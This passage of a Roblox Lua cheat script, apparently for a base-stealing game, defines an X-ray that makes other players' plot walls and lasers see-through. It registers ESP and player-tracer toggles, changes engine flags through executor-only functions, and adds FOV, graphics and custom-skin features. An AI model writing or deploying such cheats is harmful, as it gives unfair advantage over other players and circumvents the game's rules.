						if toggleStates[other] then
							toggleStates[other] = false
							local post = FeaturePostToggle[other]
							if post then pcall(post, false) end
							local updater = toggleVisualUpdaters[other]
							if updater then pcall(updater) end
						end
					end
					enableSaturatedColors()
				else
					disableSaturatedColors()
				end
			end
			_G.__ExoticTrackStopper(disableSaturatedColors)
		end
		_G._ExoticXRayFolders = {
			"Base", "PlotSign", "FriendPanel", "Cash", "Laser",
			"Decorations", "Skin", "Unlock", "Purchases",
		}
		_G._ExoticXRayOrigTrans = {}
		_G._ExoticXRayConns = {}
		_G._ExoticXRayLoopId = 0
		local function setXRayTargetTransparency(instance, alphaPercent, loopId)
			if not instance then return end
			if loopId and loopId ~= _G._ExoticXRayLoopId then return end
			local function apply(obj)
				if obj:IsA("BasePart") then
					if _G._ExoticXRayOrigTrans[obj] == nil then
						_G._ExoticXRayOrigTrans[obj] = obj.Transparency
					end
					local orig = _G._ExoticXRayOrigTrans[obj]
					if orig < 1 then
						local target = orig + (1 - orig) * alphaPercent
						if math.abs(obj.Transparency - target) > 0.01 then
							obj.Transparency = target
						end
					end
				elseif obj:IsA("TextLabel") or obj:IsA("TextButton") then
					if _G._ExoticXRayOrigTrans[obj] == nil then
						_G._ExoticXRayOrigTrans[obj] = { text = obj.TextTransparency, bg = obj.BackgroundTransparency }
					end
					local orig = _G._ExoticXRayOrigTrans[obj]
					if orig.text < 1 then
						local target = orig.text + (1 - orig.text) * alphaPercent
						if math.abs(obj.TextTransparency - target) > 0.01 then obj.TextTransparency = target end
					end
					if orig.bg < 1 then
						local target = orig.bg + (1 - orig.bg) * alphaPercent
						if math.abs(obj.BackgroundTransparency - target) > 0.01 then obj.BackgroundTransparency = target end
					end
				elseif obj:IsA("Frame") or obj:IsA("ScrollingFrame") then
					if _G._ExoticXRayOrigTrans[obj] == nil then
						_G._ExoticXRayOrigTrans[obj] = obj.BackgroundTransparency
					end
					local orig = _G._ExoticXRayOrigTrans[obj]
					if orig < 1 then
						local target = orig + (1 - orig) * alphaPercent
						if math.abs(obj.BackgroundTransparency - target) > 0.01 then obj.BackgroundTransparency = target end
					end
				elseif obj:IsA("ImageLabel") or obj:IsA("ImageButton") then
					if _G._ExoticXRayOrigTrans[obj] == nil then
						_G._ExoticXRayOrigTrans[obj] = { img = obj.ImageTransparency, bg = obj.BackgroundTransparency }
					end
					local orig = _G._ExoticXRayOrigTrans[obj]
					if orig.img < 1 then
						local target = orig.img + (1 - orig.img) * alphaPercent
						if math.abs(obj.ImageTransparency - target) > 0.01 then obj.ImageTransparency = target end
					end
					if orig.bg < 1 then
						local target = orig.bg + (1 - orig.bg) * alphaPercent
						if math.abs(obj.BackgroundTransparency - target) > 0.01 then obj.BackgroundTransparency = target end
					end
				end
			end
			pcall(apply, instance)
			for _, d in ipairs(instance:GetDescendants()) do
				if loopId and loopId ~= _G._ExoticXRayLoopId then return end
				pcall(apply, d)
			end
		end
		local function trackXRaySubtree(root, alphaPercent, loopId)
			if not root then return end
			if loopId ~= _G._ExoticXRayLoopId then return end
			setXRayTargetTransparency(root, alphaPercent, loopId)
			if loopId ~= _G._ExoticXRayLoopId then return end
			table.insert(_G._ExoticXRayConns, root.DescendantAdded:Connect(function(obj)
				if loopId ~= _G._ExoticXRayLoopId then return end
				setXRayTargetTransparency(obj, alphaPercent, loopId)
			end))
		end
		local function processPlotXRay(plot, alphaPercent, loopId)
			if not plot then return end
			for _, fname in ipairs(_G._ExoticXRayFolders) do
				if loopId ~= _G._ExoticXRayLoopId then return end
				trackXRaySubtree(plot:FindFirstChild(fname), alphaPercent, loopId)
			end
			if loopId ~= _G._ExoticXRayLoopId then return end
			table.insert(_G._ExoticXRayConns, plot.ChildAdded:Connect(function(child)
				if loopId ~= _G._ExoticXRayLoopId then return end
				for _, fname in ipairs(_G._ExoticXRayFolders) do
					if child.Name == fname then
						trackXRaySubtree(child, alphaPercent, loopId)
						break
					end
				end
			end))
			local animalPodiums = plot:FindFirstChild("AnimalPodiums")
			if animalPodiums then
				local function processPodium(podium)
					for _, child in ipairs(podium:GetChildren()) do
						if child.Name == "Claim" then
							trackXRaySubtree(child, alphaPercent, loopId)
						elseif child.Name == "Base" then
							trackXRaySubtree(child:FindFirstChild("Decorations"), alphaPercent, loopId)
						elseif child:IsA("Model") and child.Name ~= "Decorations" then
							trackXRaySubtree(child, alphaPercent, loopId)
						end
					end
				end
				for _, podium in ipairs(animalPodiums:GetChildren()) do
					processPodium(podium)
				end
				table.insert(_G._ExoticXRayConns, animalPodiums.ChildAdded:Connect(function(podium)
					if loopId ~= _G._ExoticXRayLoopId then return end
					task.wait(0.1)
					if loopId ~= _G._ExoticXRayLoopId then return end
					processPodium(podium)
				end))
			end
		end
		local function applyTransparencyToAllPlotsXRay(alphaPercent, loopId)
			local plotsFolder = workspace:FindFirstChild("Plots")
			if not plotsFolder then return end
			for _, plot in ipairs(plotsFolder:GetChildren()) do
				if loopId ~= _G._ExoticXRayLoopId then return end
				processPlotXRay(plot, alphaPercent, loopId)
				task.wait()
			end
			table.insert(_G._ExoticXRayConns, plotsFolder.ChildAdded:Connect(function(plot)
				if loopId ~= _G._ExoticXRayLoopId then return end
				task.wait(0.2)
				processPlotXRay(plot, alphaPercent, loopId)
			end))
		end
		local function setXRay(enabled)
			for _, conn in ipairs(_G._ExoticXRayConns) do
				if typeof(conn) == "RBXScriptConnection" then pcall(function() conn:Disconnect() end) end
			end
			_G._ExoticXRayConns = {}
			_G._ExoticXRayLoopId = (_G._ExoticXRayLoopId or 0) + 1
			local currentLoopId = _G._ExoticXRayLoopId
			if enabled then
				local alphaPercent = 0.5
				task.spawn(function()
					while currentLoopId == _G._ExoticXRayLoopId and not workspace:FindFirstChild("Plots") do
						task.wait(0.5)
					end
					if currentLoopId ~= _G._ExoticXRayLoopId then return end
					pcall(applyTransparencyToAllPlotsXRay, alphaPercent, currentLoopId)
				end)
			else
				local snapshot = _G._ExoticXRayOrigTrans
				_G._ExoticXRayOrigTrans = {}
				for obj, orig in pairs(snapshot) do
					pcall(function()
						if obj:IsA("BasePart") then
							obj.Transparency = orig
						elseif obj:IsA("TextLabel") or obj:IsA("TextButton") then
							obj.TextTransparency = orig.text
							obj.BackgroundTransparency = orig.bg
						elseif obj:IsA("Frame") or obj:IsA("ScrollingFrame") then
							obj.BackgroundTransparency = orig
						elseif obj:IsA("ImageLabel") or obj:IsA("ImageButton") then
							obj.ImageTransparency = orig.img
							obj.BackgroundTransparency = orig.bg
						end
					end)
				end
			end
		end
		_G.__ExoticTrackStopper(function()
			pcall(setXRay, false)
		end)
	end
	local visualSection = makeUraniumSection(tabPages.Visuals, "VISUALS")
	makeToggleNoKeybind(visualSection, "Vivid Graphics", "Vivid Graphics")
	makeToggleNoKeybind(visualSection, "Potato Graphics", "Potato Graphics")
	_G.__visualSection = visualSection
	makeToggleNoKeybind(visualSection, "ESP Players", "ESP Players")
	makeToggleNoKeybind(visualSection, "Player Tracers", "Player Tracers")
	local optimizerMode = "V1"
	local optimizerModeRefreshers = {}
	local applySky
	local skyCurrentMode
	local function refreshOptimizerModeUI()
	for _, refresh in ipairs(optimizerModeRefreshers) do pcall(refresh, optimizerMode) end
	end
	local function setOptimizerMode(mode)
	if mode == "Normal" then mode = "V1" end
	if mode == "Ultra" then mode = "V2" end
	if mode ~= "V1" and mode ~= "V2" then mode = "V1" end
	optimizerMode = mode
	_G.__optimizerMode = mode
	refreshOptimizerModeUI()
	pcall(saveConfig)
	if toggleStates["Optimizer"] and FeaturePostToggle["Optimizer"] then
	FeaturePostToggle["Optimizer"](false)
	FeaturePostToggle["Optimizer"](true)
	end
	end
	_G.__ExoticSetOptimizerMode = setOptimizerMode
	do
		local m = tostring(_G.__optimizerMode or "V1")
		if m == "Normal" then m = "V1" elseif m == "Ultra" then m = "V2" end
		if m == "V1" or m == "V2" then optimizerMode = m else optimizerMode = "V1" end
		_G.__optimizerMode = optimizerMode
	end
	do
	local optimizerActive = false
	local optimizerConn = nil
	local optimizerLightingConn = nil
	local optimizerCharConn = nil
	local optimizerWalkCancel = nil
	local defLightBrightness, defLightClock, defLightAmbient
	local removeAccessoriesEnabled = false
	local lowHarshUntil = 0
	local lowFlagGeneration = 0
	local optimizerUltraOriginals = {}
	local optimizerProcessed = setmetatable({}, { __mode = "k" })
	local optimizerRestoreToken = 0
	local function rememberUltraState(obj, state)
	if optimizerUltraOriginals[obj] == nil then optimizerUltraOriginals[obj] = state end
	end
	local function restoreUltraState()
	optimizerRestoreToken = optimizerRestoreToken + 1
	local token = optimizerRestoreToken
	local snapshot = {}
	for obj, original in pairs(optimizerUltraOriginals) do
	snapshot[#snapshot + 1] = {obj, original}
	end
	optimizerUltraOriginals = {}
	if #snapshot == 0 then return end
	task.spawn(function()
	for i, entry in ipairs(snapshot) do
	if optimizerRestoreToken ~= token or optimizerActive then return end
	local owner = _G.__ExoticDerenderOwner
	if owner and owner ~= "Optimizer" and owner ~= "Vivid Graphics" then return end
	local obj, original = entry[1], entry[2]
	pcall(function()
	if original.Parent ~= nil and obj.Parent == nil and original.Parent.Parent ~= nil then
	obj.Parent = original.Parent
	end
	if obj.Parent ~= nil then
	if original.Material ~= nil then obj.Material = original.Material end
	if original.Reflectance ~= nil then obj.Reflectance = original.Reflectance end
	if original.CastShadow ~= nil then obj.CastShadow = original.CastShadow end
	if original.Transparency ~= nil then obj.Transparency = original.Transparency end
	if original.Enabled ~= nil then obj.Enabled = original.Enabled end
	end
	end)
if i % 80 == 0 then task.wait() end  -- SMOOTHER: yield more often on Optimizer restore
	end
	end)
	end
	local lowFlags = {
	{"FIntDefaultMeshCacheSizeMB", "512"},
	{"DFIntMemCacheMaxCapacityMB", "256"},
	{"DFIntNumAssetsMaxToPreload", "1"},
	{"DFFlagEnableSoundPreloading", "false"},
	{"FFlagSlimContentProvider", "true"},
	{"DFFlagDebugSkipMeshVoxelizer", "true"},
	{"DFFlagTextureQualityOverrideEnabled", "true"},
	{"DFIntTextureQualityOverride", "0"},
	{"FIntDebugTextureManagerSkipMips", "7"},
	{"DFIntDebugLimitMinTextureResolutionWhenSkipMips", "8"},
	{"FFlagTM2SkipMipsForUnstreamable2", "true"},
	{"DFFlagDoNotSkipMipsBasedOnSystemMemoryPS", "true"},
	{"FFlagRenderUseTextureManager224", "false"},
	{"DFIntDebugFRMQualityLevelOverride", "1"},
	{"DFFlagDebugPauseVoxelizer", "true"},
	{"FFlagFastGPULightCulling3", "true"},
	{"FIntRenderLocalLightFadeInMs", "0"},
	{"FIntRenderLocalLightUpdatesMax", "1"},
	{"FIntRenderShadowmapBias", "0"},
	{"FIntSSAOMipLevels", "0"},
	{"FIntDebugForceMSAASamples", "1"},
	{"FIntDebugFRMOptionalMSAALevelOverride", "0"},
	{"FIntRobloxGuiBlurIntensity", "0"},
	{"FIntFRMMinGrassDistance", "0"},
	{"FIntFRMMaxGrassDistance", "0"},
	}
	local function applyLowFlags()
	local env = (getgenv and getgenv()) or _G
	local setter = rawget(env, "setfflag") or rawget(_G, "set_fflag")
	local getter = rawget(env, "getfflag") or rawget(_G, "get_fflag")
	if type(setter) ~= "function" then return end
	task.spawn(function()
	for i, flag in ipairs(lowFlags) do
	local canSet = true
	if type(getter) == "function" then
	local ok, current = pcall(getter, flag[1])
	canSet = ok and current ~= nil
	end
	if canSet then pcall(setter, flag[1], tostring(flag[2])) end
	if i % 20 == 0 then task.wait() end
	end
	end)
	end
	local function applyLowPermanentSettings()
	pcall(function() settings().Rendering.QualityLevel = Enum.QualityLevel.Level01 end)
	pcall(function()
	UserSettings():GetService("UserGameSettings").SavedQualityLevel = Enum.SavedQualitySetting.QualityLevel1
	end)
	pcall(function()
	Lighting.GlobalShadows = false
	Lighting.EnvironmentDiffuseScale = 0
	Lighting.EnvironmentSpecularScale = 0
	end)
	pcall(function()
	local atmosphere = Lighting:FindFirstChildOfClass("Atmosphere")
	if atmosphere then
	atmosphere.Density = 0
	atmosphere.Glare = 0
	atmosphere.Haze = 0
	end
	end)
	pcall(function()
	local terrain = workspace:FindFirstChildOfClass("Terrain")
	if terrain then
	terrain.Decoration = false
	terrain.WaterWaveSize = 0
	terrain.WaterWaveSpeed = 0
	terrain.WaterReflectance = 0
	local clouds = terrain:FindFirstChildOfClass("Clouds")
	if clouds then clouds.Enabled = false end
	end
	end)
	end
	local applyOptimizerDerender = (function(obj)
	if not obj or optimizerProcessed[obj] then return end
	if optimizerMode ~= "V2" then
	if obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Smoke")
	or obj:IsA("Fire") or obj:IsA("Sparkles") or obj:IsA("PostEffect") then
	optimizerProcessed[obj] = true
	if obj.Enabled then obj.Enabled = false end
	end
	if tick() <= lowHarshUntil then
	if obj:IsA("Decal") or obj:IsA("Texture") then
	optimizerProcessed[obj] = true
	if obj.Transparency ~= 1 then obj.Transparency = 1 end
	end
	end
	return
	end
	if type(_G.__ExoticPreserveOptimizerUI) == "function" and _G.__ExoticPreserveOptimizerUI(obj) then
	optimizerProcessed[obj] = true
	return
	end
	if obj:IsA("Accessory") or obj:IsA("Hat") or obj:IsA("Clothing")
	or obj:IsA("Shirt") or obj:IsA("Pants") or obj:IsA("ShirtGraphic") then
	optimizerProcessed[obj] = true
	rememberUltraState(obj, {Parent = obj.Parent})
	obj.Parent = nil
	elseif obj:IsA("BasePart") then
	if obj.Material == Enum.Material.Plastic and obj.Reflectance == 0 and not obj.CastShadow then
	optimizerProcessed[obj] = true
	return
	end
	optimizerProcessed[obj] = true
	rememberUltraState(obj, {
	Material = obj.Material,
	Reflectance = obj.Reflectance,
	CastShadow = obj.CastShadow,
	})
	obj.Material = Enum.Material.Plastic
	obj.Reflectance = 0
	obj.CastShadow = false
	elseif obj:IsA("Decal") or obj:IsA("Texture") then
	optimizerProcessed[obj] = true
	if obj.Transparency ~= 1 then
	rememberUltraState(obj, {Transparency = obj.Transparency})
	obj.Transparency = 1
	end
	elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam")
	or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles") then
	optimizerProcessed[obj] = true
	if obj.Enabled then
	rememberUltraState(obj, {Enabled = obj.Enabled})
	obj.Enabled = false
	end
	elseif obj:IsA("AnimationController") or obj:IsA("Animator") then
	optimizerProcessed[obj] = true
	for _, track in ipairs(obj:GetPlayingAnimationTracks()) do
	pcall(function() track:Stop(0) end)
	end
	end
	end)
	local processAllDescendants = (function()
	local roots = optimizerMode == "V2" and {workspace} or {workspace, Lighting}
	if optimizerWalkCancel then optimizerWalkCancel() end
	optimizerWalkCancel = _G.__ExoticWalkDescendantsBatched(roots, applyOptimizerDerender, function()
	return optimizerActive
	end)
	end)
	local function applyOptimizerLighting()
	defLightBrightness = defLightBrightness or Lighting.Brightness
	defLightClock = defLightClock or Lighting.ClockTime
	defLightAmbient = defLightAmbient or Lighting.OutdoorAmbient
	if optimizerMode ~= "V2" then
	applyLowPermanentSettings()
	return
	end
	Lighting.GlobalShadows = false
	Lighting.FogEnd = 1e10
	Lighting.Brightness = 1
	Lighting.EnvironmentDiffuseScale = 0
	Lighting.EnvironmentSpecularScale = 0
	for _, effect in ipairs(Lighting:GetChildren()) do
	pcall(function()
	if effect:IsA("BlurEffect") or effect:IsA("SunRaysEffect")
	or effect:IsA("ColorCorrectionEffect") or effect:IsA("BloomEffect")
	or effect:IsA("DepthOfFieldEffect") then effect.Enabled = false end
	end)
	end
	end
	local function resetOptimizerLighting()
	pcall(function()
	if defLightBrightness then Lighting.Brightness = defLightBrightness end
	if defLightClock then Lighting.ClockTime = defLightClock end
	if defLightAmbient then Lighting.OutdoorAmbient = defLightAmbient end
	Lighting.ExposureCompensation = 0
	Lighting.GlobalShadows = true
	Lighting.FogEnd = 100000
	Lighting.EnvironmentDiffuseScale = 1
	Lighting.EnvironmentSpecularScale = 1
	end)
	end
	FeaturePostToggle["Optimizer"] = function(active)
	if active then
	if optimizerActive then return end
	if _G.__ExoticExclusiveGraphics then _G.__ExoticExclusiveGraphics("Optimizer") end
	removeAccessoriesEnabled = true
	optimizerActive = true
	optimizerProcessed = setmetatable({}, { __mode = "k" })
	if optimizerMode ~= "V2" then
	lowHarshUntil = tick() + 1
	lowFlagGeneration = lowFlagGeneration + 1
	local generation = lowFlagGeneration
	applyLowFlags()
	for _, delaySeconds in ipairs({2, 6, 12, 20}) do
	task.delay(delaySeconds, function()
	if optimizerActive and optimizerMode ~= "V2" and generation == lowFlagGeneration then
	applyLowFlags()
	end
	end)
	end
	pcall(function() game:GetService("ReplicatedFirst"):RemoveDefaultLoadingScreen() end)
	end
	applyOptimizerLighting()
	if toggleStates["Purple Sky"] then
	applySky("purple")
	elseif toggleStates["Sky Changer"] then
	applySky(skyCurrentMode)
	end
	processAllDescendants()
	if optimizerConn then optimizerConn:Disconnect() end
	optimizerConn = workspace.DescendantAdded:Connect(function(obj)
	if removeAccessoriesEnabled then pcall(applyOptimizerDerender, obj) end
	end)
	if optimizerLightingConn then optimizerLightingConn:Disconnect() end
	optimizerLightingConn = Lighting.DescendantAdded:Connect(function(obj)
	if removeAccessoriesEnabled then pcall(applyOptimizerDerender, obj) end
	end)
	if optimizerCharConn then optimizerCharConn:Disconnect() end
	optimizerCharConn = Player.CharacterAdded:Connect(function(char)
	task.wait(0.5)
	if optimizerActive then
	_G.__ExoticWalkDescendantsBatched(char, applyOptimizerDerender, function() return optimizerActive end)
	end
	end)
	print("[Optimizer] Anti Lag ACTIVATED - Mode " .. optimizerMode)
	else
	if not optimizerActive then return end
	removeAccessoriesEnabled = false
	optimizerActive = false
	if _G.__ExoticReleaseGraphics then _G.__ExoticReleaseGraphics("Optimizer") end
	if optimizerWalkCancel then optimizerWalkCancel(); optimizerWalkCancel = nil end
	lowFlagGeneration = lowFlagGeneration + 1
	restoreUltraState()
	optimizerProcessed = setmetatable({}, { __mode = "k" })
	if optimizerConn then
	optimizerConn:Disconnect()
	optimizerConn = nil
	end
	if optimizerLightingConn then
	optimizerLightingConn:Disconnect()
	optimizerLightingConn = nil
	end
	if optimizerCharConn then
	optimizerCharConn:Disconnect()
	optimizerCharConn = nil
	end
	if toggleStates["Purple Sky"] then
	applySky("purple")
	elseif toggleStates["Sky Changer"] then
	applySky(skyCurrentMode)
	else
	resetOptimizerLighting()
	end
	print("[Optimizer] Anti Lag DEACTIVATED")
	end
	end
end
_G.__ExoticTrackStopper(function()
if optimizerActive and FeaturePostToggle["Optimizer"] then FeaturePostToggle["Optimizer"](false) end
end)
	makeToggleWithInput(visualSection, "FOV", "Custom FOV", "FOV",
	function(v) return tostring(v) end,
	function(n) return math.clamp(math.floor(n+0.5), 30, 120) end
	)
	do
	local fovActive = false
	local fovConn = nil
	local defaultFOV = 90
	local originalFOV = nil
	local function enableFOV()
	if fovActive then return end
	fovActive = true
	toggleStates["Custom FOV"] = true
	if fovConn then fovConn:Disconnect() end
	local cam = workspace.CurrentCamera
	if cam and originalFOV == nil then originalFOV = cam.FieldOfView end
	fovConn = RunService.RenderStepped:Connect((function()
	if not fovActive then return end
	local activeCamera = workspace.CurrentCamera
	local desiredFOV = speedValues.FOV or 90
	if activeCamera and math.abs(activeCamera.FieldOfView - desiredFOV) > 0.01 then
	activeCamera.FieldOfView = desiredFOV
	end
	end))
	if cam then cam.FieldOfView = speedValues.FOV or 90 end
	task.defer(saveConfig)
	end
	local function disableFOV()
	if not fovActive then return end
	fovActive = false
	toggleStates["Custom FOV"] = false
	if fovConn then
	fovConn:Disconnect()
	fovConn = nil
	end
	local cam = workspace.CurrentCamera
	if cam then cam.FieldOfView = originalFOV or defaultFOV end
	originalFOV = nil
	task.defer(saveConfig)
	end
	FeaturePostToggle["Custom FOV"] = function(active)
	if active then enableFOV() else disableFOV() end
	end
	_G.__ExoticTrackStopper(disableFOV)
	if toggleStates["Custom FOV"] then task.defer(enableFOV) end
	end
	makeToggleNoKeybind(visualSection, "Stretchz Res", "Stretchz Res")
	do
	local stretchRezEnabled = false
	local stretchRezConn = nil
	local STRETCH_FOV = 90
	local DEFAULT_FOV = 90
	local function applyStretchFOV(val)
	local cam = workspace.CurrentCamera
	if cam then
	pcall(function() cam.FieldOfView = val end)
	end
	end
	local function enableStretchRez()
	if stretchRezEnabled then return end
	stretchRezEnabled = true
	toggleStates["Stretchz Res"] = true
	local cam = workspace.CurrentCamera
	if not cam then return end
	if stretchRezConn then stretchRezConn:Disconnect() end
	stretchRezConn = RunService.RenderStepped:Connect((function()
	if not stretchRezEnabled then return end
	local intensity = math.clamp(tonumber(speedValues.StretchIntensity) or 0.75, 0, 1.5)
	local stretchFov = math.clamp(tonumber(speedValues.FOV) or STRETCH_FOV, 30, 120)
	if toggleStates["Custom FOV"] then
		applyStretchFOV(stretchFov)
	else
		applyStretchFOV(STRETCH_FOV)
	end
	pcall(function()
	local vp = cam.ViewportSize
	local curAspect = vp.X / math.max(vp.Y, 1)
	local targetScale = math.clamp((1420 / 1080) / curAspect, 0.3, 1.5)
	local scaleY = 1 + (targetScale - 1) * intensity
	cam.CFrame = cam.CFrame * CFrame.new(0, 0, 0, 1, 0, 0, 0, scaleY, 0, 0, 0, 1)
	end)
	end))
	applyStretchFOV(STRETCH_FOV)
	task.defer(saveConfig)
	end
	local function disableStretchRez()
	stretchRezEnabled = false
	toggleStates["Stretchz Res"] = false
	if stretchRezConn then
	stretchRezConn:Disconnect()
	stretchRezConn = nil
	end
	local cam = workspace.CurrentCamera
	if cam then
	pcall(function() cam.FieldOfView = DEFAULT_FOV end)
	end
	task.defer(saveConfig)
	end
	FeaturePostToggle["Stretchz Res"] = function(active)
	if active then enableStretchRez() else disableStretchRez() end
	end
	_G.__ExoticTrackStopper(disableStretchRez)
	if toggleStates["Stretchz Res"] then task.defer(enableStretchRez) end
	end
	do
	local originals=setmetatable({}, {__mode="k"})
	local hiddenSkinParts=setmetatable({}, {__mode="k"})
	local generation=0
	local enabled=false
	local function restoreSkinParts(c)
		local saved=c and hiddenSkinParts[c]
		if not saved then return end
		for part,props in pairs(saved) do
			if part and part.Parent then pcall(function() part.Transparency=props.Transparency; part.LocalTransparencyModifier=props.LocalTransparencyModifier end) end
		end
		hiddenSkinParts[c]=nil
	end
	local function applySkinLegHides(c,skin)
		if not c then return end
		local names={}
		if skin.hideLeftLeg then for _,n in ipairs({"LeftUpperLeg","LeftLowerLeg","LeftFoot","Left Leg","LeftToe"}) do names[#names+1]=n end end
		if skin.hideRightLeg then for _,n in ipairs({"RightUpperLeg","RightLowerLeg","RightFoot","Right Leg","RightToe"}) do names[#names+1]=n end end
		if #names==0 then return end
		local saved={}; hiddenSkinParts[c]=saved
		for _,name in ipairs(names) do local part=c:FindFirstChild(name); if part and part:IsA("BasePart") and not saved[part] then saved[part]={Transparency=part.Transparency,LocalTransparencyModifier=part.LocalTransparencyModifier}; part.Transparency=1; part.LocalTransparencyModifier=1 end end
	end
	local function mark(o) pcall(function() o:SetAttribute("_ExoticVioletteSkin",true) end); return o end
	local function clearObjects(c)
		if not c then return end
		for _,o in ipairs(c:GetDescendants()) do if o:GetAttribute("_ExoticVioletteSkin") then pcall(function() o:Destroy() end) end end
	end
	local function clearAccessories(c)
		if not c then return end
		for _,o in ipairs(c:GetChildren()) do if o:IsA("Accessory") or o:IsA("Accoutrement") then pcall(function() o:Destroy() end) end end
	end
	local function attach(c,h,a)
		if not a or not a:IsA("Accessory") then return false end
		mark(a); pcall(function() h:AddAccessory(a) end); if a.Parent~=c then a.Parent=c end
		local handle=a:FindFirstChild("Handle"); if not handle or not handle:IsA("BasePart") then return a.Parent==c end
		local ha=handle:FindFirstChildWhichIsA("Attachment"); if not ha then return a.Parent==c end
		local ba
		for _,o in ipairs(c:GetDescendants()) do if o:IsA("Attachment") and o.Name==ha.Name and not o:IsDescendantOf(a) then ba=o; break end end
		local bp=ba and ba.Parent
		if bp and bp:IsA("BasePart") then
			handle.Anchored=false; handle.CanCollide=false; handle.CanTouch=false; handle.CanQuery=false; handle.Massless=true
			handle.CFrame=bp.CFrame*ba.CFrame*ha.CFrame:Inverse()
			local w=Instance.new("WeldConstraint"); w.Name="ExoticVioletteAccessoryWeld"; w.Part0=bp; w.Part1=handle; w.Parent=handle
		end
		return true
	end
	local function addAsset(c,h,id)
		local ok,objs=pcall(function() return game:GetObjects("rbxassetid://"..tostring(id)) end)
		if not ok or type(objs)~="table" or #objs==0 then local x; local q=pcall(function() x=game:GetService("InsertService"):LoadAsset(id) end); if q and x then objs={x} else return false end end
		local added=false
		for _,root in ipairs(objs) do
			local list={}
			if root:IsA("Accessory") or root:IsA("Shirt") or root:IsA("Pants") or root:IsA("ShirtGraphic") or root:IsA("CharacterMesh") then list={root} else for _,o in ipairs(root:GetDescendants()) do if o:IsA("Accessory") or o:IsA("Shirt") or o:IsA("Pants") or o:IsA("ShirtGraphic") or o:IsA("CharacterMesh") then table.insert(list,o) end end end
			for _,src in ipairs(list) do
				local x=mark(src:Clone())
				if x:IsA("Accessory") then attach(c,h,x) else for _,old in ipairs(c:GetChildren()) do if old.ClassName==x.ClassName then old:Destroy() end end; x.Parent=c end
				added=true
			end
			pcall(function() root:Destroy() end)
		end
		return added
	end
	local function headless(c,on)
		local head=c and c:FindFirstChild("Head"); if not head then return end
		local t=on and 1 or 0; head.Transparency=t; head.LocalTransparencyModifier=t
		for _,o in ipairs(head:GetChildren()) do if o:IsA("Decal") or o:IsA("Texture") then o.Transparency=t end end
	end
	local function apply(c)
		local h=c and c:FindFirstChildOfClass("Humanoid"); if not h then return false end
		generation=generation+1; local token=generation; clearObjects(c); restoreSkinParts(c)
		local old; pcall(function() old=h:GetAppliedDescription() end); if old and not originals[c] then originals[c]=old:Clone() end
		clearAccessories(c)
		if old then
			local d=old:Clone()
			for _,p in ipairs({"HatAccessory","HairAccessory","FaceAccessory","NeckAccessory","ShouldersAccessory","FrontAccessory","BackAccessory","WaistAccessory","ShirtAccessory","PantsAccessory","JacketAccessory","SweaterAccessory","ShortsAccessory","TShirtAccessory","DressSkirtAccessory"}) do pcall(function() d[p]="" end) end
			pcall(function() d.Shirt=0; d.Pants=0; d.GraphicTShirt=0 end)
			local skin=getVioletteSkinSet(violetteSkinMode) or VIOLETTE_SKIN_SETS["1"]
			pcall(function()
				d.HatAccessory=skin.hats or ""; d.HairAccessory=skin.hair or ""
				if skin.head then d.Head=skin.head end
				if skin.face then d.Face=skin.face end
				for property,value in pairs(skin.scales or {}) do d[property]=value end
				h:ApplyDescription(d)
			end); d:Destroy()
		end
		task.wait(); if not enabled or token~=generation or not c.Parent then return false end
		local skin=getVioletteSkinSet(violetteSkinMode) or VIOLETTE_SKIN_SETS["1"]
		for _,id in ipairs(skin.accessories or {}) do addAsset(c,h,id) end
		for _,id in ipairs(skin.clothing or {}) do addAsset(c,h,id) end
		headless(c,skin.headless==true); applySkinLegHides(c,skin); return true
	end
	local function clear(c)
		generation=generation+1; c=c or Player.Character; if not c then return end; clearObjects(c); restoreSkinParts(c)
		local h=c:FindFirstChildOfClass("Humanoid"); local old=originals[c]
		if h and old then pcall(function() h:ApplyDescription(old:Clone()) end) else headless(c,false) end
	end
	FeaturePostToggle["Awoken Custom Skins"]=function(on) enabled=on==true; if enabled then task.spawn(apply,Player.Character) else clear(Player.Character) end end
	_G._KawatanSkinColor = violetteSkinMode
	_G.__ExoticVioletteSkinSet=function(mode)
		mode=tostring(mode); if not getVioletteSkinSet(mode) then return violetteSkinMode end
		violetteSkinMode=mode; _G._KawatanSkinColor=mode; if enabled then task.spawn(apply,Player.Character) end; saveConfig(); return mode
	end
	local lastSkinHalloweenMode = toggleStates["Halloween Mode"] == true
	_G.__ExoticRefreshVioletteSkinTheme = function()
		local halloweenActive = toggleStates["Halloween Mode"] == true
		if halloweenActive == lastSkinHalloweenMode then return false end
		lastSkinHalloweenMode = halloweenActive
		_L.refreshVioletteSkinCatalog()
		if enabled and Player.Character then task.spawn(apply, Player.Character) end
		if _G.__ExoticRefreshSkinGalleryTheme then pcall(_G.__ExoticRefreshSkinGalleryTheme) end
		return true
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(c) if enabled then task.wait(.75); if enabled then task.spawn(apply,c) end end end))
	_G.__ExoticTrackStopper(function() enabled=false; clear(Player.Character) end)
	if toggleStates["Awoken Custom Skins"] then
		enabled=true
		task.defer(apply, Player.Character)
	end
	end
	do
		local EXOTIC_FACE_ID = 130358633870322
		local EXOTIC_HAT_ID = 94521095218096
		local EXOTIC_PANTS_ID = 6961229907
		local EXOTIC_SHIRT_ID = 9039263987
		local enabled = false
		local assetCache = {}
		local function loadAsset(id)
			if assetCache[id] then return assetCache[id] end
			local root
			local ok, objs = pcall(function() return game:GetObjects("rbxassetid://" .. tostring(id)) end)
			if ok and type(objs) == "table" and objs[1] then
				root = objs[1]
			else
				pcall(function() root = game:GetService("InsertService"):LoadAsset(id) end)
			end
			if root then assetCache[id] = root end
			return root
		end
		local function findFirst(root, className)
			if not root then return nil end
			if root:IsA(className) then return root end
			return root:FindFirstChildWhichIsA(className, true)
		end
		local function mark(o) pcall(function() o:SetAttribute("_ExoticSkin", true) end); return o end
		local function restoreChar(c)
			if not c then return end
			for _, o in ipairs(c:GetDescendants()) do
				if o:GetAttribute("_ExoticSkin") then pcall(function() o:Destroy() end) end
			end
			for _, itemName in ipairs({"Shirt", "Pants"}) do
				local item = c:FindFirstChildOfClass(itemName)
				local saved = c:GetAttribute("_ExoticOrig" .. itemName .. "Template")
				local hadItem = c:GetAttribute("_ExoticOrigHad" .. itemName)
				if hadItem ~= nil then
					if hadItem then
						if not item then item = Instance.new(itemName); item.Parent = c end
						if saved then item.Template = saved end
					elseif item then item:Destroy() end
					c:SetAttribute("_ExoticOrig" .. itemName .. "Template", nil)
